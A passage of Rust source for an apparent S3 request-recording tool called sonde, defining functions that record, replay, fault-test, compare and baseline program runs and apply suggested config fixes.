    /// on the demo's store (`endpoint`), that it sent nothing alone
    /// (`{ head, ways: [] }`).
    pub fn no_requests(command: String, endpoint: String) -> JsonValue {
        if endpoint == "demo" {
            return json!({ "head": to_json(sonde_analysis::pointed::no_requests_demo()), "ways": [] });
        }
        let words: Vec<String> = command.split_whitespace().map(str::to_string).collect();
        to_json(sonde_analysis::pointed::no_requests(&words))
    }

    /// A run's record as `aws s3api` (`cli`) or unsigned curl (`curl`),
    /// written for `shell` (`sh`, `powershell`, `cmd`; `platform`: this
    /// platform's).
    pub fn copy(
        path: String,
        id: f64,
        kind: String,
        shell: String,
    ) -> Result<Option<String>, String> {
        let shell = reqlog::copy::Shell::named(&shell)
            .ok_or_else(|| format!("no shell {shell}: sh, powershell or cmd"))?;
        Ok(full_record(&path, id as u64)?.map(|r| {
            if kind == "curl" {
                reqlog::copy::as_curl(&r, shell)
            } else {
                reqlog::copy::as_aws_cli(&r, shell)
            }
        }))
    }

    /// Starts recording: a local endpoint forwarding to `endpoint`, refusing
    /// what the `[record] policy` of the project in `cwd` (the command
    /// bar's folder) forbids, as a program run there is; none, allow
    /// (39.0: a choice of the Record form's own, a second way to say it).
    /// What to point an application at, and the run file.
    pub async fn start(endpoint: String, cwd: Option<String>) -> Result<JsonValue, String> {
        let cwd = cwd.filter(|c| !c.is_empty()).map(std::path::PathBuf::from);
        begin(endpoint, String::new(), None, cwd, None).await
    }

    /// Runs `command` in a pseudo-terminal with its S3 requests recorded:
    /// the program's output arrives as `{ data }` events (and goes into the
    /// run, timed), keys go back with [`Runs::input`]. Resolves with
    /// `{ exit, path }` when the program ends; the recording ends with it.
    pub async fn run(
        command: String,
        cwd: Option<String>,
        endpoint: String,
        policy: String,
        cols: f64,
        rows: f64,
        #[args(event)] output: Callback<JsonValue>,
    ) -> Result<JsonValue, String> {
        let (code, path) = run_recorded(
            &command,
            cwd.as_deref(),
            endpoint,
            policy,
            cols,
            rows,
            &output,
            None,
            true,
        )
        .await?;
        Ok(json!({ "exit": code, "path": path }))
    }

    /// Runs the command of the run at `path` again, in the folder it ran in,
    /// on its endpoint, as [`Runs::run`] runs one typed into the command
    /// bar. The command is read from the run's file here. A run sonde did
    /// not record into its runs folder (opened from a file, a link, a
    /// drop) is anyone's: its command starts only when `confirmed` is
    /// `{ command, cwd }` exactly as they would run, which the app sends
    /// once the user has read them and said yes; otherwise the call is
    /// refused with `kind: "confirm"` and those two, to ask with.
    pub async fn run_again(
        path: String,
        cols: f64,
        rows: f64,
        confirmed: JsonValue,
        #[args(event)] output: Callback<JsonValue>,
    ) -> Result<JsonValue, String> {
        let (command, cwd, endpoint) = again_in(&sonde().paths().runs(), &path, &confirmed)?;
        let policy = header_of(Path::new(&path))
            .and_then(|h| h.policy)
            .unwrap_or_else(|| "allow".into());
        let (code, path) = run_recorded(
            &command,
            cwd.as_deref(),
            endpoint,
            policy,
            cols,
            rows,
            &output,
            None,
            true,
        )
        .await?;
        Ok(json!({ "exit": code, "path": path }))
    }

    /// Text for the running program (what the user typed into its terminal).
    pub fn input(data: String) -> bool {
        RUNNING
            .lock()
            .as_mut()
            .is_some_and(|r| r.write(data.as_bytes()))
    }

    /// The running program's terminal size, in cells.
    pub fn resize(cols: f64, rows: f64) -> bool {
        RUNNING
            .lock()
            .as_ref()
            .is_some_and(|r| r.resize(cols as u16, rows as u16))
    }

    /// Ends the running program; a trial ends with it (no further scenario
    /// runs, and nothing of the trial is kept).
    /// A program still starting is ended as soon as it runs. Whether
    /// the stop took effect (false: nothing was running).
    pub fn kill() -> bool {
        let trial = TRYING.load(std::sync::atomic::Ordering::SeqCst);
        if trial {
            TRIAL_STOPPED.store(true, std::sync::atomic::Ordering::SeqCst);
        }
        stop_program(trial) | (trial && data::stop())
    }

    /// The budget the run's program has in its project's `sonde.toml`
    /// (found from the folder it ran in), for the charts to draw:
    /// `{ maxErrors, maxWaitingMs }`, each null where it gives
    /// none; null for a run with no folder or a project with no budget.
    pub fn budget(path: String) -> JsonValue {
        let Some(dir) = header_of(Path::new(&path))
            .and_then(|h| h.cwd)
            .and_then(|d| sonde_analysis::code::local_dir(Path::new(&d)))
        else {
            return JsonValue::Null;
        };
        match project_budget(&dir) {
            Some(b) => json!({
                "maxRequests": b.requests,
                "maxErrors": b.errors,
                "maxWaitingMs": b.waiting_ms,
                "maxTransferBytes": b.transfer,
            }),
            None => JsonValue::Null,
        }
    }

    /// What trying a run's program under faults would run, said before
    /// it runs: `{ command, cwd, scenarios: [{ name, about, maxTimes, data }], project,
    /// notes, sharesPlace, confirmPlace, cleanExit, external }`. `data`: a trial of
    /// what is left in the store (a crash, two copies); `notes` why one is not
    /// tried, as phrases. `external`: the run
    /// was not recorded here, and [`Runs::trial`] wants its command
    /// confirmed. `project`: the scenarios are the `sonde.toml`'s own;
    /// `sharesPlace`: the run writes, and neither `{trial}` in the command
    /// nor `SONDE_TRIAL` in its keys gives each run a place, so every run
    /// would write where the clean run wrote; `confirmPlace`: and the store
    /// is not the demo's, so [`Runs::trial`] refuses the trial unless told
    /// `same_place`;
    /// `cleanExit` null when the run's exit code was not kept (0 is assumed).
    pub fn trial_plan(path: String) -> Result<JsonValue, String> {
        let s = open_run(&path)?;
        let plan = sonde_analysis::trial_plan::of(&s, &sonde().paths().runs()).map_err(err_msg)?;
        let (data, _) = plan.data(&[], &s, data::on_demo(&s)).map_err(err_msg)?;
        let of_data = data.scenarios();
        Ok(json!({
            // shown whole, as it runs (the dialog asks before a command
            // from elsewhere starts): as typed when recorded here
            "command": plan.command,
            "cwd": plan.cwd,
            "scenarios": plan
                .scenarios
                .iter()
                .chain(&of_data)
                .map(|s| json!({
                    "name": s.name,
                    "about": s.about,
                    // the attempts in a row it may be asked to fail (`name:N`)
                    "maxTimes": (!plan.project
                        && sonde_proxy::fault::PRESSED.contains(&s.name.as_str()))
                    .then_some(sonde_proxy::fault::MAX_TIMES),
                    // a trial of the data: sonde's own, beside a project's
                    "data": of_data.iter().any(|d| d.name == s.name),
                }))
                .collect::<Vec<_>>(),
            "project": plan.project,
            "notes": data.notes,
            "sharesPlace": plan.shares_place,
            "confirmPlace": shares_place(&plan, &s),
            "cleanExit": sonde_analysis::index::get(Path::new(&path)).exit,
            "external": origin(&path) == Origin::Elsewhere,
        }))
    }

    /// Tries a run's program under faults: its recorded command runs
    /// again in its recorded folder, once per scenario (`scenarios` by
    /// name, `slowdown:3` to fail each request's first three attempts;
    /// none: the plan's), each run recorded to
    /// `trials/<run>.<scenario>.sonde` and judged against the clean run.
    /// Events: `{ scenario, state: "running" }`, the program's output as
    /// `{ data, scenario }`, then `{ scenario, state: "done", trial }`.
    /// Resolves with `{ path, trials, cancelled, notes }` (what else there is
    /// to know of the data, as phrases); [`Runs::kill`]
    /// cancels, and a cancelled trial keeps nothing. The run's earlier
    /// verdicts are replaced. What the program may do is `policy`'s. A
    /// trial whose runs would all write to one place (the plan's
    /// `confirmPlace`) is refused unless `same_place` asks for it. The
    /// command of a run that was not recorded here starts only with
    /// `confirmed`, as [`Runs::run_again`]'s.
    pub async fn trial(
        path: String,
        scenarios: Vec<String>,
        policy: String,
        same_place: bool,
        cols: f64,
        rows: f64,
        confirmed: JsonValue,
        #[args(event)] output: Callback<JsonValue>,
    ) -> Result<JsonValue, String> {
        // a run the runs directory lists, its own or one written elsewhere
        // with `-o`: its trials are kept beside it, as `run --trial -o` keeps them
        let (file, _) = listed_run(&sonde().paths().runs(), &path)?;
        let of = file
            .file_name()
            .map(|n| n.to_string_lossy().into_owned())
            .unwrap_or_default();
        let clean = open_run(&path)?;
        let plan =
            sonde_analysis::trial_plan::of(&clean, &sonde().paths().runs()).map_err(err_msg)?;
        let (of_data, chosen) = plan
            .data(&scenarios, &clean, data::on_demo(&clean))
            .map_err(err_msg)?;
        policy_of(&policy)?;
        may_start(
            origin(&path),
            &plan.command,
            plan.cwd.as_deref(),
            &confirmed,
        )?;
        if shares_place(&plan, &clean) && !same_place {
            return Err(err_msg(SHARES_PLACE));
        }
        let clean_exit = sonde_analysis::index::get(&file).exit.unwrap_or(0);
        try_under(
            &file, &of, &clean, clean_exit, &plan, chosen, &of_data, &policy, same_place, cols,
            rows, &output,
        )
        .await
    }

    /// The case an agent would be given of a run, made and kept until it is
    /// asked with ([`Runs::review`]) or let go: `{ id, about, case, agents:
    /// [{ name, command }], earlier: { path, claims } | null, folder }`.
    /// `redact`: names as tokens, no code and no output. `folder`: where the
    /// program's code is, when the user chose one; `lang`: the app's, which
    /// the claims are asked for in.
    pub async fn review_plan(
        path: String,
        redact: bool,
        folder: Option<String>,
        lang: String,
    ) -> Result<JsonValue, String> {
        tokio::task::spawn_blocking(move || {
            crate::review::plan(&path, redact, folder.as_deref(), &lang)
        })
        .await
        .map_err(err_msg)?
    }

    /// Asks an agent (`command`, which reads the case on its standard input)
    /// with the case that was shown, holds its answer to the recording and
    /// keeps it with the run. `{ review }`, or `{ failed, detail }` (`start`,
    /// `ended`, `late`, `stopped`, `unread`). Events: `{ again: "facts", n }`
    /// or `{ again: "unread" }` as it is asked once more.
    pub async fn review(
        id: f64,
        command: String,
        #[args(event)] output: Callback<JsonValue>,
    ) -> Result<JsonValue, String> {
        let (tx, mut rx) = tokio::sync::mpsc::unbounded_channel();
        let asked = tokio::task::spawn_blocking(move || {
            crate::review::ask(id as u32, &command, |e| drop(tx.send(e)))
        });
        while let Some(e) = rx.recv().await {
            output.post(e);
        }
        asked.await.map_err(err_msg)?
    }

    /// Ends the agent being asked: nothing of its answer is kept. Whether
    /// one was.
    pub fn review_stop() -> bool {
        crate::review::stop()
    }

    /// Lets go of the case shown (its dialog is closed).
    pub fn review_forget() {
        crate::review::forget()
    }

    /// What replaying a run on `endpoint` would send: the plan, the
    /// prefix it would write under, the buckets.
    pub fn replay_plan(path: String, endpoint: String) -> Result<JsonValue, String> {
        let original = full_run(&path)?;
        let s = sonde();
        let base = s.client(&endpoint).map_err(crate::state::err)?;
        let opts = ReplayOptions {
            prefix: replay::default_prefix(),
            buckets: Vec::new(),
        };
        Ok(json!({
            "plan": replay::plan(&original.records, &opts),
            "prefix": opts.prefix,
            "buckets": replay::buckets_of(&original.records, &opts),
            "endpoint": endpoint,
            "url": base.config().endpoint.as_str(),
            // the probes of what it relies on, asked afterwards
            "relies": probes::relies::relied_on(&original.records).len(),
        }))
    }

    /// Replays a run on `endpoint` under `prefix`, cleans up, compares,
    /// and asks the store the probes of what the program relies on: `{ path,
    /// plan, comparison, removed, relies, cost }`. Everything it wrote under
    /// `prefix`, and the probes under `sonde-probe/`, is removed after.
    pub async fn replay(
        path: String,
        endpoint: String,
        prefix: String,
    ) -> Result<JsonValue, String> {
        let s = sonde();
        let original = full_run(&path)?;
        let base = s.client(&endpoint).map_err(crate::state::err)?;
        let out = sonde_analysis::run::fresh_path(
            &s.paths().runs(),
            &format!("{}-replay", chrono::Local::now().format("%Y%m%d-%H%M%S")),
        );
        let prefix = replay::normalize_prefix(&prefix)?;
        let opts = ReplayOptions {
            prefix,
            buckets: Vec::new(),
        };
        let file = out.clone();
        let relies = probes::relies::relied_on(&original.records);
        let bucket = replay::buckets_of(&original.records, &opts)
            .into_iter()
            .next();
        let price = |ep: &str, records: &[reqlog::Record]| {
            let c =
                sonde_analysis::profile::profile(records, &crate::state::request_prices_for(ep))
                    .cost;
            json!({ "endpoint": ep, "amount": c.amount, "currency": c.currency })
        };
        let recorded = price(&original.header.endpoint, &original.records);
        let target = endpoint.clone();
        let (run, relied) = background(async move {
            let run = replay::replay_to_file(&base, &original, &opts, &out, |_, _| {}).await?;
            // what it relies on, asked of the store it was replayed on; kept with the replay
            let relied = match &bucket {
                Some(b) => probes::relies::answer(&s, &target, b, &relies)
                    .await
                    .unwrap_or_else(|_| probes::relies::unasked(&relies)),
                None => Vec::new(),
            };
            if !relied.is_empty() {
                sonde_analysis::index::set(
                    &out,
                    sonde_analysis::index::Change::Relies(
                        serde_json::to_value(&relied).unwrap_or_default(),
                    ),
                );
            }
            Ok::<_, String>((run, relied))
        })
        .await
        .map_err(err_msg)?
        .map_err(err_msg)?;
        let _ = sonde_analysis::run::compress(&file);
        let replayed = RunFile::open(&file).map(|r| r.records).unwrap_or_default();
        let mut doc = to_json(run);
        doc["relies"] = json!(relied);
        doc["cost"] = json!([recorded, price(&endpoint, &replayed)]);
        Ok(doc)
    }

    /// Two runs side by side: how their answers compare (a replay's
    /// records name the original's), and each as a transcript for a diff.
    pub async fn compare(a: String, b: String) -> Result<JsonValue, String> {
        tokio::task::spawn_blocking(move || {
            let (sa, sb) = (open_run(&a)?, open_run(&b)?);
            let price = |s: &RunFile| crate::state::request_prices_for(&s.header.endpoint);
            let latency = sonde_analysis::profile::latency_changes(
                &sonde_analysis::profile::profile(&sa.records, &price(&sa)),
                &sonde_analysis::profile::profile(&sb.records, &price(&sb)),
            );
            // what the program relies on, as the replay asked its store
            let relies = [&b, &a]
                .iter()
                .find_map(|p| sonde_analysis::index::get(Path::new(p)).relies)
                .unwrap_or_else(|| json!([]));
            // and whether it fits that store, in a line
            let comparison = replay::compare(&sa.records, &sb.records, &[]);
            let replayed = replay::is_replay(&sb.records);
            let fit = replayed.then(|| {
                let relied: Vec<probes::relies::Relied> =
                    serde_json::from_value(relies.clone()).unwrap_or_default();
                let asked = probes::relies::Asked {
                    requests: sa.records.len(),
                    compared: comparison.compared,
                    differ: comparison.differ(),
                };
                probes::relies::fit(&relied, &sb.header.endpoint, asked)
            });
            let tried = replayed
                .then(|| sonde_analysis::index::get(Path::new(&b)).tried)
                .flatten();
            let cost = |s: &RunFile| {
                let c = sonde_analysis::profile::profile(&s.records, &price(s)).cost;
                json!({ "endpoint": s.header.endpoint, "amount": c.amount, "currency": c.currency })
            };
            Ok(json!({
                "latency": latency,
                "endpoints": [&sa.header.endpoint, &sb.header.endpoint],
                "relies": relies,
                "fit": fit,
                "cost": [cost(&sa), cost(&sb)],
                "tried": tried,
                "comparison": comparison,
                "a": replay::transcript(&sa.records),
                "b": replay::transcript(&sb.records),
            }))
        })
        .await
        .map_err(err_msg)?
    }

    /// What the program of the run at `path` relies on, and how each store it
    /// was replayed on answered, by that store's newest replay: `{ relies,
    /// stores }`; null where no replay of it is kept.
    pub async fn coverage(path: String) -> Result<JsonValue, String> {
        tokio::task::spawn_blocking(move || {
            let run = full_run(&path)?;
            Ok(coverage_of(
                &run.header,
                &run.records,
                &sonde().paths().runs(),
            ))
        })
        .await
        .map_err(err_msg)?
    }

    /// Two runs of a program, before and after a change: requests, time,
    /// cost and findings, by kind of request.
    pub async fn compare_runs(before: String, after: String) -> Result<JsonValue, String> {
        tokio::task::spawn_blocking(move || {
            // one reckoned before the other is opened: a run of either
            // size is held with what the other amounts to, not with it (the
            // later counted against what the earlier's findings would save)
            let run = |path: &str, against: Option<&sonde_analysis::profile::Run>| {
                let s = open_run(path)?;
                let prices = crate::state::request_prices_for(&s.header.endpoint);
                let mut run = sonde_analysis::profile::Run::analysed(
                    &s.header, &s.records, &s.vitals, &prices,
                );
                if let Some(a) = against {
                    run.measure(&s.records, a);
                }
                Ok::<_, String>((sonde_analysis::program::key_of(&s.header), run))
            };
            let (ka, a) = run(&before, None)?;
            let (kb, b) = run(&after, Some(&a))?;
            Ok(to_json(
                sonde_analysis::profile::compare_runs(&a, &b)
                    .of_programs(ka.as_deref(), kb.as_deref())
                    .of_exits((
                        sonde_analysis::fixloop::failed(Path::new(&before)),
                        sonde_analysis::fixloop::failed(Path::new(&after)),
                    )),
            ))
        })
        .await
        .map_err(err_msg)?
    }

    /// A run against its program's run before it (the fix loop): `{ program,
    /// previous, change, findings, unsaved }`. `findings` are the run's and
    /// those of the run before it no longer has, each with its `state`
    /// (fixed, less, back, new, open), `predicted` and, when fixed or less,
    /// `measured` (`{ requests, ms }`) and `saved` (a phrase). `change` is
    /// `compareRuns`'s, none for a program's first run. Null for a run
    /// that is no run of a program. Its findings are kept with the
    /// program's when it is the program's newest run.
    pub async fn since_last(path: String) -> Result<JsonValue, String> {
        tokio::task::spawn_blocking(move || {
            // the run's findings as its plan ranks them: what each was
            // predicted to save is said beside what it saved
            let (s, a) = analysis_of(&path)?;
            // kept where `show` and `check` keep them: the runs folder for a
            // run it lists (one written with `-o` too), else its own folder
            let dir = sonde().paths().runs();
            let history = if listed_run(&dir, &path).is_ok() {
                dir
            } else {
                sonde_analysis::fixloop::folder_of(Path::new(&path))
            };
            Ok(to_json(a.since_last(
                &history,
                Path::new(&path),
                &s.header,
                &s.records,
                &crate::state::request_prices_for,
            )))
        })
        .await
        .map_err(err_msg)?
    }

    /// The programs run here, newest first: each with its last runs'
    /// figures (oldest first, for a trend), its baseline, and whether its
    /// newest run is past it (more than 10% more requests or waiting).
    pub async fn programs() -> Result<JsonValue, String> {
        tokio::task::spawn_blocking(move || {
            let dir = sonde().paths().runs();
            let mut by: std::collections::BTreeMap<String, Vec<(String, PathBuf)>> =
                Default::default();
            // each program's command as its newest run wrote it
            let mut commands = Newest::default();
            // its own runs and those written elsewhere with `-o`, as listed
            for (p, _) in sonde_analysis::index::runs(&dir) {
                if let Some(h) = header_of(&p)
                    && let Some(k) = sonde_analysis::program::key_of(&h)
                {
                    commands.insert(k.clone(), (h.created.to_rfc3339(), h.command.clone()));
                    by.entry(k).or_default().push((h.created.to_rfc3339(), p));
                }
            }
            let bases = baselines();
            let mut out: Vec<(String, JsonValue)> = by
                .into_iter()
                .map(|(key, mut runs)| {
                    runs.sort();
                    let n = runs.len();
                    let points: Vec<_> = runs
                        .iter()
                        .rev()
                        .take(12)
                        .rev()
                        .filter_map(|(_, p)| run_point(p))
                        .collect();
                    let base = bases.get(&key).and_then(|name| {
                        let p = dir.join(name);
                        p.is_file().then(|| run_point(&p)).flatten()
                    });
                    let latest = points.last();
                    // the limits `sonde check` holds the run to, the default tolerance
                    let tolerance = sonde_analysis::program::DEFAULT_TOLERANCE;
                    let regressed = match (latest, &base) {
                        (Some(l), Some(b)) if l.path != b.path => {
                            sonde_analysis::program::past_baseline(l, b, tolerance)
                        }
                        _ => false,
                    };
                    let limits = base
                        .as_ref()
                        .map(|b| sonde_analysis::program::baseline_limits(b, tolerance));
                    let newest = runs.last().map(|r| r.0.clone()).unwrap_or_default();
                    (
                        newest.clone(),
                        json!({
                            "command": commands.get(&key),
                            "program": key,
                            "runs": n,
                            "latest": runs.last().map(|r| r.1.to_string_lossy().into_owned()),
                            "created": newest,
                            "points": points,
                            "baseline": base.as_ref().map(|b| b.path.clone()),
                            "monthly": sonde_analysis::program::monthly_cost(&points)
                                .map(|(cost, per_day)| json!({ "cost": cost, "perDay": per_day })),
                            "baselinePoint": base,
                            "limits": limits,
                            "regressed": regressed,
                        }),
                    )
                })
                .collect();
            out.sort_by(|a, b| b.0.cmp(&a.0));
            Ok(JsonValue::Array(out.into_iter().map(|(_, v)| v).collect()))
        })
        .await
        .map_err(err_msg)?
    }

    /// The program a run ran, over its runs up to it (30 at most, oldest
    /// first, as `check` reckons them: [`sonde_analysis::program::runs_upto`]),
    /// its baseline run, and this run checked against it as `sonde check`
    /// checks it (its project's [check]; else 10% to grow, no new warning):
    /// `{ program, runs, baseline, check }`; `null` for a replay or a
    /// recording without a command.
    pub async fn history(path: String) -> Result<JsonValue, String> {
        tokio::task::spawn_blocking(move || {
            let header = header_of(Path::new(&path));
            let command = header.as_ref().and_then(|h| h.command.clone());
            let Some(key) = header.as_ref().and_then(sonde_analysis::program::key_of) else {
                return Ok(JsonValue::Null);
            };
            let dir = sonde().paths().runs();
            // the program's runs up to this one, written here or elsewhere
            // with `-o`, as `check` reckons them: this run's history
            let created = header.as_ref().map(|h| h.created).unwrap_or_default();
            let runs = sonde_analysis::program::runs_upto(&dir, &key, Path::new(&path), created);
            // each run with the commit its code was at
            let dated: Vec<(
                sonde_analysis::program::RunPoint,
                Option<sonde_analysis::run::GitStamp>,
            )> = runs
                .into_iter()
                .filter_map(|p| Some((run_point(&p)?, header_of(&p).and_then(|h| h.git))))
                .collect();
            let commits: Vec<_> = dated.iter().map(|(_, g)| g.clone()).collect();
            let runs: Vec<_> = dated.iter().map(|(r, _)| r.clone()).collect();
            let base = baselines()
                .get(&key)
                .map(|name| dir.join(name))
                .filter(|p| p.is_file());
            // the project's [check], as `sonde check` reads it for this run
            let found = header
                .as_ref()
                .and_then(|h| sonde_analysis::project::of_run(h, None));
            let project = found
                .as_ref()
                .map(|p| p.file.check.clone())
                .unwrap_or_default();
            let tolerance = project
                .tolerance
                .map_or(sonde_analysis::program::DEFAULT_TOLERANCE, |t| t / 100.0);
            // a baseline other than the run, else the project's budget and
            // known findings alone, as `sonde check` holds a run with none
            let other = base.as_ref().filter(|b| b.to_string_lossy() != path);
            let alone = project.budget().unwrap_or_default();
            let holds = alone.max_requests.is_some()
                || alone.max_waiting_ms.is_some()
                || alone.max_errors.is_some()
                || alone.max_transfer.is_some()
                || project.known().is_some();
            let check = if other.is_some() || holds {
                let read = |p: &str| -> Result<_, String> {
                    let s = open_run(p)?;
                    let pr = sonde_analysis::profile::profile(
                        &s.records,
                        &crate::state::request_prices_for(&s.header.endpoint),
                    );
                    let ob = sonde_analysis::episode::observations_of(
                        &s.header,
                        &s.records,
                        &episodes(&s.records),
                    );
                    let pt = sonde_analysis::program::run_point(
                        p,
                        &s.header.created.to_rfc3339(),
                        &s.records,
                        &pr,
                        &ob,
                    );
                    Ok((pt, s, pr, ob))
                };
                let (rp, rs, rpr, mut rob) = read(&path)?;
                let baseline = other.map(|b| read(&b.to_string_lossy())).transpose()?;
                // held as `sonde check` holds it: its project's [check]
                // (its budget, its known findings, what it keeps on
                // purpose, its tolerance), and a demo run's times not
                sonde_analysis::program::mark_expected(&mut rob, &project.expect);
                let budget = sonde_analysis::program::Budget {
                    tolerance: baseline.is_some().then_some(tolerance),
                    // (a limit that does not read, which `sonde check`
                    // refuses, is not held; the findings known still are)
                    ..project
                        .budget()
                        .unwrap_or_else(|_| sonde_analysis::program::Budget {
                            known: project.known(),
                            ..Default::default()
                        })
                }
                .timed_by(&rs.header, baseline.as_ref().map(|b| &b.1.header));
                let mut c = sonde_analysis::program::check(
                    (&rp, &rs.records, &rpr, &rob),
                    baseline
                        .as_ref()
                        .map(|(bp, bs, bpr, bob)| (bp, &bs.records[..], bpr, &bob[..])),
                    &budget,
                );
                // a run that failed or sent nothing has its findings gone
                // for that reason: no tightening is made of it, nor of one
                // cut short (as `check`)
                if c.empty
                    || rs.header.incomplete
                    || sonde_analysis::fixloop::failed(Path::new(&path)).is_some()
                {
                    c.loose.clear();
                }
                // the same check as a pull request's comment, with what the run
                // went through to pass against its baseline (as `check` writes it)
                let md = sonde_analysis::program::check_comment(
                    &c,
                    &sonde_analysis::program::Comment {
                        currency: &rp.currency,
                        findings: &rob,
                        points: Some((&rp, baseline.as_ref().map(|b| &b.0))),
                        verify: None,
                        incomplete: rs.header.incomplete,
                        ..Default::default()
                    },
                );
                // the new warnings as phrases too, each the run's finding it reads as, so the
                // app says them in its language (empty: said as they read)
                let mut said = c.new_warnings.clone();
                let mut phrases: Vec<_> = c
                    .new_warnings
                    .iter()
                    .map(|w| {
                        rob.iter()
                            .find(|o| o.level == "warn" && &o.text == w)
                            .map(|o| o.phrases.clone())
                            .unwrap_or_default()
                    })
                    .collect();
                // a finding `[check.findings]` does not know, or more of
                // one, is said as the finding it is, as a new warning is
                // (not as a row of its own: it has no figure of the run's)
                for g in &c.findings {
                    let o = rob
                        .iter()
                        .find(|o| sonde_analysis::profile::finding_identity(o) == g.identity);
                    let text = o.map_or(g.text.clone(), |o| o.text.clone());
                    if !said.contains(&text) {
                        said.push(text);
                        phrases.push(o.map(|o| o.phrases.clone()).unwrap_or_default());
                    }
                }
                let mut check = json!(c);
                check["newWarnings"] = json!(said);
                check["newWarningPhrases"] = json!(phrases);
                if let Some(rows) = check["verdicts"].as_array_mut() {
                    rows.retain(|v| v["what"] != "findings");
                }
                Some((check, md))
            } else {
                None
            };
            let (check, markdown) = match check {
                Some((c, md)) => (Some(c), Some(md)),
                None => (None, None),
            };
            // what one of its operations takes, run by run, and since when it is worse
            let trends = sonde_analysis::trend::trends(&runs);
            // the baseline's own figures, though it be older than the runs shown,
            // and what a run may grow to before `sonde check` fails it
            let base_point = base.as_ref().and_then(|b| run_point(b));
            let limits = base_point
                .as_ref()
                .map(|b| sonde_analysis::program::baseline_limits(b, tolerance));
            // where it went past the baseline, and the commits on either side
            let since = base_point
                .as_ref()
                .and_then(|b| sonde_analysis::program::since(&dated, b, tolerance))
                .map(|s| {
                    // whether its code change can be shown: only between runs recorded here, as
                    // `code_change` refuses another's (an imported run, one written with `-o`)
                    let mut s = json!(s);
                    let here = s["firstPast"]
                        .as_str()
                        .is_some_and(|p| origin(p) == Origin::Recorded);
                    s["recorded"] = json!(here);
                    s
                });
            // the CI loop: the sonde.toml that holds the program, what it
            // holds it to, and the GitHub Action's step that runs it
            let held = found.as_ref().map(|p| held_by(p, &project));
            let ci = header.as_ref().map(|h| ci_of(&dir, h, &path));
            Ok(json!({
                "program": key,
                "project": held,
                "ci": ci,
                // the key the runs are grouped by, and this run's command whole
                "command": command,
                "runs": runs,
                "commits": commits,
                "since": since,
                "trends": trends,
                "baseline": base.map(|b| b.to_string_lossy().into_owned()),
                "baselinePoint": base_point,
                "limits": limits,
                "check": check,
                "markdown": markdown,
                // what the run's last trial found (`sonde run --trial`)
                "trials": trials_of(Path::new(&path)),
            }))
        })
        .await
        .map_err(err_msg)?
    }

    /// What changed in the program's code between two of its runs: the files
    /// `git diff` names between their commits (at most 6, the ones its
    /// findings' requests came from first), each before and after, with the
    /// lines of the later run's findings. `{ from, to, files: [{ path, old,
    /// new, notes: [{ line, text }] }], more }`.
    pub async fn code_change(before: String, after: String) -> Result<JsonValue, String> {
        if origin(&after) == Origin::Elsewhere {
            // (the app says it in its own words, by its kind)
            return Err(json!({
                "sonde": true,
                "kind": "elsewhere",
                "message": "code change is only shown for runs recorded on this machine",
            })
            .to_string());
        }
        tokio::task::spawn_blocking(move || code_change_of(&before, &after))
            .await
            .map_err(err_msg)?
    }

    /// Makes a run its program's baseline (`on`), or no longer: one of the
    /// folder's by its name, one written elsewhere (`-o`) and listed with
    /// them by its whole path, as `sonde check --set-baseline` keeps it.
    pub fn set_baseline(path: String, on: bool) -> Result<bool, String> {
        let dir = sonde().paths().runs();
        let name = baseline_name(&dir, &path)?;
        let key = header_of(Path::new(&path))
            .and_then(|h| sonde_analysis::program::key_of(&h))
            .ok_or_else(|| err_msg("only a run of a program has a baseline"))?;
        sonde_analysis::index::update(&dir, |ix| {
            let now = ix.folder.baselines.get(&key);
            let change = if on {
                Some(sonde_analysis::index::Change::Baseline(Some(name.clone())))
            } else if now == Some(&name) {
                Some(sonde_analysis::index::Change::Baseline(None))
            } else {
                None
            };
            (change.map(|c| (key.clone(), c)).into_iter().collect(), ())
        })
        .map_err(err_msg)?;
        Ok(true)
    }

    /// A run's output as timed lines, for lining up with its operations.
    /// Off the interface's thread: a run not yet read is read whole.
    pub async fn log_lines(path: String) -> Result<JsonValue, String> {
        tokio::task::spawn_blocking(move || {
            let s = open_run(&path)?;
            Ok(to_json(sonde_analysis::logs::lines(&s.logs)))
        })
        .await
        .map_err(err_msg)?
    }

    /// The running recording, or null.
    pub fn current() -> JsonValue {
        let guard = RECORDING.lock();
        let Some(r) = guard.as_ref() else {
            return JsonValue::Null;
        };
        let (set, unset) = r.proxy.env();
        json!({
            "url": r.proxy.url(),
            "path": r.path.to_string_lossy(),
            "endpoint": r.endpoint,
            "requests": r.log.list(&reqlog::Filter::default(), 1).first().map(|x| x.id).unwrap_or(0),
            "exports": shell_exports(&set, &unset),
        })
    }

    /// The demo's job, written afresh (any fix applied before undone) into
    /// its folder: `{ command, cwd }`, which Run runs on the demo store.
    pub fn demo_job() -> Result<JsonValue, String> {
        let dir = write_tour(sonde_core::tour::JOB)?;
        Ok(json!({ "command": sonde_core::tour::COMMAND, "cwd": dir }))
    }

    /// The demo job's finding fixed in its file (the HEAD before each GET
    /// gone), as a person would change the code: run again, it sends what
    /// the fixed code sends.
    pub fn demo_fix() -> Result<bool, String> {
        write_tour(&sonde_core::tour::fixed_job()).map(|_| true)
    }

    /// A finding's setting fix as an edit of the program's own file: the
    /// one line where its folder sets the key now, and that line with the
    /// fix's value (`{ file, place, line, before, after }`); null where it is
    /// no exact edit ([`sonde_analysis::fixedit::plan`]), or the run was
    /// recorded elsewhere (its folder is not this machine's to change).
    pub async fn fix_plan(path: String, identity: String) -> Result<JsonValue, String> {
        tokio::task::spawn_blocking(move || Ok(to_json(edit_of(&path, &identity)?)))
            .await
            .map_err(err_msg)?
    }

    /// Makes the edit [`Runs::fix_plan`] showed, only if it is still the
    /// one shown: the same file, line, before and after planned now, and
    /// that line of the file still the before. Nothing of the file is kept:
    /// the edit itself is, here, for [`Runs::fix_undo`] by the `id` given
    /// back. `{ id, file, place, line, before, after }`.
    pub async fn fix_apply(
        path: String,
        identity: String,
        file: String,
        line: u32,
        before: String,
        after: String,
    ) -> Result<JsonValue, String> {
        tokio::task::spawn_blocking(move || {
            let e = edit_of(&path, &identity)?
                .filter(|e| {
                    e.file == Path::new(&file)
                        && e.line == line as usize
                        && e.before == before
                        && e.after == after
                })
                .ok_or_else(|| {
                    err_msg("the file has changed since the edit was shown: not edited")
                })?;
            sonde_analysis::fixedit::apply(&e).map_err(err_msg)?;
            let id = FIX_ID.fetch_add(1, std::sync::atomic::Ordering::Relaxed) + 1;
            FIXES.lock().insert(id, e.clone());
            let mut v = to_json(&e);
            v["id"] = json!(id);
            Ok(v)
        })
        .await
        .map_err(err_msg)?
    }

    /// The `sonde.toml` History offers to write for a run, shown whole
    /// before it is written ([`toml_plan_of`]): `{ file, place, before,
